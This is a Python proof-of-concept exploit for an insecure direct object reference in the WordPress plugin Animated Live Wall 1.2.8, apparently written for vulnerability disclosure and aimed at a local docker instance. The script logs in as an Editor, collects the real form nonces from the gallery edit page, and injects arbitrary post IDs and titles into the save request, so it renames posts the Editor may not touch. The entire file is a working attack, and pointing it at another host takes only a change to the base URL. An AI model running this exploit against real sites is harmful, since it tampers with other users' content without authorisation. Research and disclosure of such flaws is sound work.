#!/usr/bin/env python3
"""
Ethical PoC: IDOR in Animated Live Wall 1.2.8 (_alw_save_settings / save_post).

An Editor (who legitimately can edit the gallery CPT) submits the gallery save
form with attacker-controlled image-ids[] / image-title[] entries. The plugin
calls wp_update_post() on every supplied ID WITHOUT an edit_post capability
check per item, letting the Editor rename posts they must not be able to touch.

Run against the local docker test instance only.
"""
import sys
import http.cookiejar
import urllib.request
import urllib.parse
from html.parser import HTMLParser

BASE = "http://localhost:8090"
USER = "editor1"
PASSWORD = "editorpass"


class FormGrabber(HTMLParser):
    """Collect default name=value pairs of the main #post edit form."""

    def __init__(self):
        super().__init__()
        self.fields = []  # list of (name, value) in document order
        self._in_textarea = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "input":
            name = a.get("name")
            if not name:
                return
            itype = (a.get("type") or "text").lower()
            if itype in ("submit", "button", "image", "file"):
                return
            if itype in ("checkbox", "radio") and "checked" not in a:
                return
            self.fields.append((name, a.get("value", "")))
        elif tag == "textarea" and a.get("name"):
            self._in_textarea = a["name"]
            self.fields.append((self._in_textarea, ""))
        elif tag == "option" and "selected" in a:
            # attach selected option value to the most recent select-less handling is skipped
            pass

    def handle_data(self, data):
        if self._in_textarea is not None:
            name, _ = self.fields[-1]
            self.fields[-1] = (name, (self.fields[-1][1] or "") + data)

    def handle_endtag(self, tag):
        if tag == "textarea":
            self._in_textarea = None


def build_opener():
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    opener.addheaders = [("User-Agent", "alw-idor-poc/1.0")]
    return opener, cj


def post(opener, url, data):
    body = urllib.parse.urlencode(data, doseq=True).encode()
    req = urllib.request.Request(url, data=body)
    return opener.open(req, timeout=30)


def get(opener, url):
    return opener.open(urllib.request.Request(url), timeout=30)


def login(opener, cj):
    # WP requires a test cookie to be present.
    cj.set_cookie(http.cookiejar.Cookie(
        0, "wordpress_test_cookie", "WP+Cookie+check", None, False,
        "localhost", False, False, "/", True, False, None, False, None, None, {}))
    data = {
        "log": USER, "pwd": PASSWORD, "wp-submit": "Log In",
        "redirect_to": BASE + "/wp-admin/", "testcookie": "1",
    }
    resp = post(opener, BASE + "/wp-login.php", data)
    resp.read()
    names = [c.name for c in cj]
    if not any(n.startswith("wordpress_logged_in") for n in names):
        print("[!] Login failed. Cookies:", names)
        sys.exit(1)
    print(f"[+] Logged in as {USER!r} (editor).")


def main():
    if len(sys.argv) != 4:
        print("usage: alw_idor_poc.py <gallery_id> <target_id> <payload_title>")
        sys.exit(2)
    gallery_id, target_id, payload = sys.argv[1], sys.argv[2], sys.argv[3]

    opener, cj = build_opener()
    login(opener, cj)

    edit_url = f"{BASE}/wp-admin/post.php?post={gallery_id}&action=edit"
    page = get(opener, edit_url).read().decode("utf-8", "replace")
    if "alw_save_nonce" not in page:
        print("[!] alw_save_nonce not found on the gallery edit page.")
        sys.exit(1)

    g = FormGrabber()
    g.feed(page)
    # Keep only the fields that belong to the post-save flow; dropping obvious
    # duplicates by keeping the first occurrence.
    data = {}
    for name, value in g.fields:
        if name in ("image-ids[]", "image-title[]", "image-link[]"):
            continue  # we set these ourselves
        data.setdefault(name, value)

    # Ensure the core editpost action fields are present and correct.
    data["action"] = "editpost"
    data["post_ID"] = gallery_id
    data.setdefault("originalaction", "editpost")
    data.setdefault("post_type", "animated_live_wall")

    print(f"[+] Harvested {len(data)} form fields incl. real _wpnonce + alw_save_nonce.")
    print(f"    _wpnonce      = {data.get('_wpnonce','<none>')}")
    print(f"    alw_save_nonce= {data.get('alw_save_nonce','<none>')}")

    # --- The injection: attacker adds a target post ID + new title ---------
    data_list = list(data.items())
    data_list.append(("image-ids[]", target_id))
    data_list.append(("image-title[]", payload))
    data_list.append(("image-link[]", ""))

    print(f"[*] Submitting gallery save with injected image-ids[]={target_id} "
          f"title={payload!r} ...")
    resp = post(opener, BASE + "/wp-admin/post.php", data_list)
    code = resp.getcode()
    resp.read()
    print(f"[+] Server responded HTTP {code}. Save submitted.")


if __name__ == "__main__":
    main()
